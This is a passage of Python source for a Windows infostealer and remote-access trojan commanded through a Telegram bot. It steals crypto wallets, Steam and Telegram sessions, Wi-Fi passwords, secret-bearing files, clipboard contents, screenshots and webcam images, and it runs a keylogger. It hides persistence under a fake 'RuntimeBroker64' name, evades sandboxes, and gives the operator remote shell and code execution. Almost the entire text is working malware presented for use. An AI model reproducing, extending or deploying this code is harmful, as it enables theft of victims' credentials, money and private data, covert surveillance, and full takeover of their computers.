        "TronLink-Chrome": Path(la)  / "Google/Chrome/User Data/Default/Local Extension Settings/ibnejdfjmmkpcnlpebklmnkoeoihofec",
    }
    for name, path in wallet_paths.items():
        if not path.exists():
            continue
        try:
            tmp_dir = Path(tempfile.mkdtemp())
            dst     = tmp_dir / name
            if path.is_dir():
                sh.copytree(str(path), str(dst))
            else:
                dst.mkdir(parents=True, exist_ok=True)
                sh.copy2(path, dst / path.name)
            zp = Path(os.getenv("TEMP", "")) / f"{name}.zip"
            with zipfile.ZipFile(zp, "w", zipfile.ZIP_DEFLATED) as z:
                for f in dst.rglob("*"):
                    if f.is_file():
                        z.write(f, f.relative_to(dst))
            send_file(zp)
            zp.unlink(missing_ok=True)
            sh.rmtree(tmp_dir, ignore_errors=True)
            results.append(name)
        except Exception as e:
            send(f"*Wallet err [{name}]:* `{e}`")
    send("*Wallets exfil'd:* " + (", ".join(results) if results else "none found"))

def steal_steam():
    import winreg, shutil as sh
    steam_base = None
    reg_paths  = [
        (winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\WOW6432Node\Valve\Steam"),
        (winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Valve\Steam"),
        (winreg.HKEY_CURRENT_USER,  r"SOFTWARE\Valve\Steam"),
    ]
    for hive, sub in reg_paths:
        try:
            k = winreg.OpenKey(hive, sub)
            path, _ = winreg.QueryValueEx(k, "InstallPath")
            winreg.CloseKey(k)
            steam_base = Path(path)
            break
        except:
            pass
    if not steam_base or not steam_base.exists():
        for candidate in [
            Path("C:/Program Files (x86)/Steam"),
            Path("C:/Program Files/Steam"),
            Path(os.getenv("LOCALAPPDATA", "")) / "Steam",
        ]:
            if candidate.exists():
                steam_base = candidate
                break
    if not steam_base or not steam_base.exists():
        send("*Steam:* not found")
        return
    out_files = list(steam_base.glob("ssfn*"))
    cfg = steam_base / "config"
    for name in ("config.vdf", "loginusers.vdf", "SteamAppData.vdf"):
        p = cfg / name
        if p.exists():
            out_files.append(p)
    out_files += [f for f in steam_base.glob("*.vdf") if f not in out_files]
    if not out_files:
        send("*Steam:* no session files found")
        return
    for f in out_files:
        send_file(f)
    send(f"*Steam:* {len(out_files)} files sent from `{steam_base}`")

def steal_telegram():
    import tempfile, shutil as sh
    tg_base = Path(os.getenv("APPDATA", "")) / "Telegram Desktop/tdata"
    if not tg_base.exists():
        send("*Telegram:* tdata not found")
        return
    tmp = Path(tempfile.mkdtemp()) / "tdata"
    sh.copytree(str(tg_base), str(tmp),
                ignore=sh.ignore_patterns("*.db", "user_data"))
    zp = Path(os.getenv("TEMP", "")) / "tdata.zip"
    with zipfile.ZipFile(zp, "w", zipfile.ZIP_DEFLATED) as z:
        for f in tmp.rglob("*"):
            if f.is_file():
                z.write(f, f.relative_to(tmp))
    send_file(zp)
    zp.unlink(missing_ok=True)
    sh.rmtree(tmp, ignore_errors=True)

def steal_wifi():
    try:
        out_ = subprocess.check_output(
            ["netsh", "wlan", "show", "profiles"],
            text=True, stderr=subprocess.DEVNULL,
        )
        profiles = re.findall(r"All User Profile\s*:\s*(.+)", out_)
        lines    = []
        for p in profiles:
            p = p.strip()
            try:
                detail = subprocess.check_output(
                    ["netsh", "wlan", "show", "profile", p, "key=clear"],
                    text=True, stderr=subprocess.DEVNULL,
                )
                pwd = re.search(r"Key Content\s*:\s*(.+)", detail)
                lines.append(f"`{p}` : `{pwd.group(1).strip() if pwd else 'hidden'}`")
            except:
                pass
        send("*WiFi passwords:*\n" + ("\n".join(lines) if lines else "none"))
    except:
        pass

def steal_files():
    import tempfile, shutil as sh
    home = Path.home()
    scan_roots = [
        home / "Desktop",
        home / "Documents",
        home / "Downloads",
        home / "OneDrive",
        home / "OneDrive - Personal",
        Path(os.getenv("USERPROFILE", str(home))),
    ]
    extensions = {
        ".txt", ".pdf", ".doc", ".docx", ".xls", ".xlsx",
        ".key", ".pem", ".ppk", ".ovpn", ".wallet", ".dat",
        ".kdbx", ".psafe3", ".json", ".csv", ".xml", ".env",
        ".cfg", ".ini", ".conf", ".rdp", ".p12", ".pfx",
        ".sql", ".db", ".sqlite", ".log",
    }
    keywords = {
        "seed", "wallet", "recovery", "mnemonic", "private",
        "password", "passwd", "secret", "backup", "2fa",
        "credential", "api_key", "apikey", "token", "auth",
        "login", "account", "access_key", "aws", "azure",
        "ssh", "id_rsa", "id_ed25519", "keepass", "bitwarden",
    }
    targets = []
    for root in scan_roots:
        if not root.exists():
            continue
        try:
            for f in root.rglob("*"):
                try:
                    if not f.is_file():
                        continue
                    if f.stat().st_size > 20 * 1024 * 1024:
                        continue
                    if f.stat().st_size == 0:
                        continue
                    if (f.suffix.lower() in extensions
                            or any(kw in f.name.lower() for kw in keywords)):
                        targets.append(f)
                except:
                    continue
        except:
            continue
    if not targets:
        send("*Files:* nothing found")
        return
    batch_size = 100
    batches    = [targets[i:i+batch_size]
                  for i in range(0, min(len(targets), 300), batch_size)]
    for batch_i, batch in enumerate(batches):
        zp = Path(os.getenv("TEMP", "")) / f"files_{batch_i}.zip"
        with zipfile.ZipFile(zp, "w", zipfile.ZIP_DEFLATED) as z:
            for f in batch:
                try:
                    z.write(f, f"{f.parent.name}/{f.name}")
                except:
                    pass
        send_file(zp)
        zp.unlink(missing_ok=True)
    send(f"*Files:* {len(targets)} found, {min(len(targets),300)} sent")

def steal_clipboard():
    try:
        u32  = ctypes.windll.user32
        k32_ = ctypes.windll.kernel32
        u32.OpenClipboard(0)
        h = u32.GetClipboardData(13)
        if h:
            ptr = k32_.GlobalLock(h)
            if ptr:
                text = ctypes.wstring_at(ptr)
                k32_.GlobalUnlock(h)
                if text.strip():
                    send(f"*Clipboard text:*\n```\n{text[:3000]}\n```")
        u32.CloseClipboard()
    except:
        pass
    try:
        PIL_Image = _import("PIL.Image")
        import io, tempfile as tf
        img = PIL_Image.grabclipboard()
        if img:
            out = Path(tf.mktemp(suffix=".png"))
            img.save(out)
            send_photo(out)
            out.unlink(missing_ok=True)
    except:
        pass

def screenshot():
    import tempfile
    mss = _import("mss")
    with mss.mss() as s:
        for i, mon in enumerate(s.monitors[1:], 1):
            out = Path(tempfile.mktemp(suffix=".png"))
            img = s.grab(mon)
            mss.tools.to_png(img.rgb, img.size, output=str(out))
            send_photo(out)
            out.unlink(missing_ok=True)

def webcam_snap():
    import tempfile
    cv2 = _import("cv2")
    for idx in range(3):
        cap = cv2.VideoCapture(idx)
        if not cap.isOpened():
            continue
        for _ in range(5):
            cap.read()
        ret, frame = cap.read()
        cap.release()
        if ret:
            out = Path(tempfile.mktemp(suffix=".jpg"))
            cv2.imwrite(str(out), frame)
            send_photo(out)
            out.unlink(missing_ok=True)
            return
    send("*Webcam:* no device found")

def persist():
    import winreg
    exe     = sys.executable
    methods = []
    try:
        k = winreg.OpenKey(
            winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Run",
            0, winreg.KEY_SET_VALUE,
        )
        winreg.SetValueEx(k, "RuntimeBroker64", 0, winreg.REG_SZ, exe)
        winreg.CloseKey(k)
        methods.append("HKCU\\Run")
    except:
        pass
    try:
        startup = Path(os.getenv("APPDATA", "")) / \
                  "Microsoft/Windows/Start Menu/Programs/Startup"
        shutil.copy2(exe, startup / "RuntimeBroker64.exe")
        methods.append("Startup folder")
    except:
        pass
    try:
        subprocess.run(
            ["schtasks", "/create", "/tn", "RuntimeBroker64Update",
             "/tr", exe, "/sc", "onlogon", "/rl", "highest", "/f"],
            capture_output=True, timeout=10,
        )
        methods.append("Scheduled task")
    except:
        pass
    try:
        k = winreg.OpenKey(
            winreg.HKEY_CURRENT_USER,
            r"Environment",
            0, winreg.KEY_SET_VALUE,
        )
        winreg.SetValueEx(k, "UserInitMprLogonScript", 0, winreg.REG_SZ, exe)
        winreg.CloseKey(k)
        methods.append("UserInitMprLogonScript")
    except:
        pass
    send(f"*Persist:* `{exe}`\nMethods: {', '.join(methods) if methods else 'none'}")

def shell(cmd: str):
    try:
        out_ = subprocess.check_output(
            cmd, shell=True,
            stderr=subprocess.STDOUT,
            timeout=30, text=True,
        )
        send(f"```\n{out_[:3800]}\n```")
    except subprocess.CalledProcessError as e:
        send(f"```\n{(e.output or '')[:3800]}\n```")
    except Exception as e:
        send(f"*Error:* `{e}`")

def dl_file(path: str):
    p = Path(path.strip())
    if p.exists() and p.is_file():
        send_file(p)
    else:
        send(f"*DL:* not found `{path}`")

def ul_file(url: str, dest: str):
    try:
        r   = _session().get(url.strip(), timeout=60, stream=True)
        dst = Path(dest.strip())
        dst.parent.mkdir(parents=True, exist_ok=True)
        with open(dst, "wb") as f:
            for chunk in r.iter_content(65536):
                f.write(chunk)
        send(f"*UL:* saved to `{dest}` ({dst.stat().st_size} bytes)")
    except Exception as e:
        send(f"*UL error:* `{e}`")

def exec_py(code: str):
    import io, contextlib
    buf = io.StringIO()
    try:
        with contextlib.redirect_stdout(buf), contextlib.redirect_stderr(buf):
            exec(code, {"__builtins__": __builtins__})
    except Exception as e:
        buf.write(f"\nException: {e}")
    send(f"```\n{buf.getvalue()[:3800]}\n```")

# ── keylogger ─────────────────────────────────────────────────────────────────

_keylog_buf    = []
_keylog_active = False
_keylog_thread = None

def keystart():
    global _keylog_active, _keylog_thread, _keylog_buf
    if _keylog_active:
        send("*Keylogger:* already running")
        return
    keyboard = _import("keyboard")
    _keylog_active = True
    _keylog_buf    = []
    def _listener():
        while _keylog_active:
            ev = keyboard.read_event(suppress=False)
            if ev.event_type == "down":
                _keylog_buf.append(ev.name)
    _keylog_thread = threading.Thread(target=_listener, daemon=True)
    _keylog_thread.start()
    send("*Keylogger:* started")

def keydump():
    global _keylog_active, _keylog_buf
    _keylog_active = False
    if not _keylog_buf:
        send("*Keylog:* empty")
        return
    text = " ".join(_keylog_buf)
    out  = Path(os.getenv("TEMP", "")) / f"{hashlib.md5(b'kl').hexdigest()[:8]}.txt"
    out.write_text(text, encoding="utf-8")
    send_file(out)
    out.unlink(missing_ok=True)
    _keylog_buf = []

# ── helper send text ──────────────────────────────────────────────────────────

def _send_text(results: list, tag: str, empty_msg: str):
    out = Path(os.getenv("TEMP", "")) / f"{hashlib.md5(tag.encode()).hexdigest()[:8]}.txt"
    sep = "\n\n" if tag in ("creds", "cc") else "\n"
    out.write_text(sep.join(results) if results else empty_msg, encoding="utf-8")
    send_file(out)
    out.unlink(missing_ok=True)

def steal_all():
    for fn in [
        sysinfo, steal_browsers, steal_cookies, steal_cc,
        steal_autofill, steal_history, steal_discord, steal_wallets,
        steal_extensions, steal_steam, steal_telegram, steal_wifi,
        steal_files, steal_clipboard, screenshot,
    ]:
        try:
            fn()
        except:
            pass

# ── C2 polling loop ───────────────────────────────────────────────────────────

_last_update   = 0
_POLL_INTERVAL = 2
_MAX_BACKOFF   = 60

def _get_updates():
    global _last_update
    try:
        r = _session().get(
            f"{_bot_url()}/getUpdates",
            params={"offset": _last_update + 1, "timeout": 30, "limit": 10},
            timeout=35,
        )
        data = r.json()
        if not data.get("ok"):
            return []
        updates = data["result"]
        if updates:
            _last_update = updates[-1]["update_id"]
        return updates
    except:
        return []

_DISPATCH = {
    "/info":        sysinfo,
    "/steal_all":   steal_all,
    "/browsers":    steal_browsers,
    "/cookies":     steal_cookies,
    "/cc":          steal_cc,
    "/autofill":    steal_autofill,
    "/history":     steal_history,
    "/discord":     steal_discord,
    "/wallets":     steal_wallets,
    "/extensions":  steal_extensions,
    "/steam":       steal_steam,
    "/telegram":    steal_telegram,
    "/wifi":        steal_wifi,
    "/files":       steal_files,
    "/clipboard":   steal_clipboard,
    "/screen":      screenshot,
    "/webcam":      webcam_snap,
    "/keystart":    keystart,
    "/keydump":     keydump,
    "/persist":     persist,
}

def _handle(text: str):
    text = text.strip()
    if text in _DISPATCH:
        threading.Thread(target=_DISPATCH[text], daemon=True).start()
        return
    if text.startswith("/sh "):
        threading.Thread(target=shell, args=(text[4:],), daemon=True).start()
    elif text.startswith("/py "):
        threading.Thread(target=exec_py, args=(text[4:],), daemon=True).start()
    elif text.startswith("/dl "):
        dl_file(text[4:])
    elif text.startswith("/ul "):
        parts = text[4:].split(" ", 1)
        if len(parts) == 2:
            ul_file(parts[0], parts[1])
        else:
            send("*Usage:* `/ul <url> <dest_path>`")
    elif text == "/help":
        cmds = " ".join(sorted(_DISPATCH.keys()))
        send(
            "*Commands:*\n"
            f"{cmds}\n\n"
            "/sh `<cmd>` — shell\n"
            "/py `<code>` — exec Python\n"
            "/dl `<path>` — download file\n"
            "/ul `<url> <dest>` — upload file to victim"
        )

def c2_loop():
    send(
        f"🟢 *Online* — `{socket.gethostname()}` / `{os.getenv('USERNAME')}`\n"
        f"Send /help for command list."
    )
    backoff = _POLL_INTERVAL
    while True:
        try:
            updates = _get_updates()
            backoff = _POLL_INTERVAL
            for upd in updates:
                msg = upd.get("message") or upd.get("edited_message")
                if not msg:
                    continue
                txt = msg.get("text", "")
                if txt:
                    threading.Thread(target=_handle, args=(txt,), daemon=True).start()
        except:
            backoff = min(backoff * 2, _MAX_BACKOFF)
        time.sleep(backoff + random.uniform(0, 1))

def run():
    if _check_sandbox():
        sys.exit(0)
    _jitter(base=5, spread=2)
    threading.Thread(target=c2_loop, daemon=False).start()

if __name__ == "__main__":
    run()